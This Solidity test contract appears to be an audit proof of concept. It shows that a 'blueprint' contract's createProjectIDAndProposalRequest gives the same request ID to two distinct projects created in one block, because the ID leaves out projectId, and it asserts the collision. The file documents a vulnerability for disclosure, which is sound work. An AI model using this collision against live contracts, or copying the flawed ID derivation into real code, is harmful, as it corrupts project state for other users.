// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L14_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 p1 = keccak256(abi.encodePacked("project-one"));
        bytes32 p2 = keccak256(abi.encodePacked("project-two"));

        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL = "https://app.crestal.network";

        vm.startPrank(attacker);
        bytes32 r1 = blueprint.createProjectIDAndProposalRequest(p1, recParam, serverURL);
        bytes32 r2 = blueprint.createProjectIDAndProposalRequest(p2, recParam, serverURL);
        vm.stopPrank();

        // requestID omits projectId, so two distinct projects in the same block collide
        assertEq(r1, r2, "requestID collision expected");

        // both projects now point at the same proposal requestID
        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, stored2, "projects share requestProposalID");
    }
}

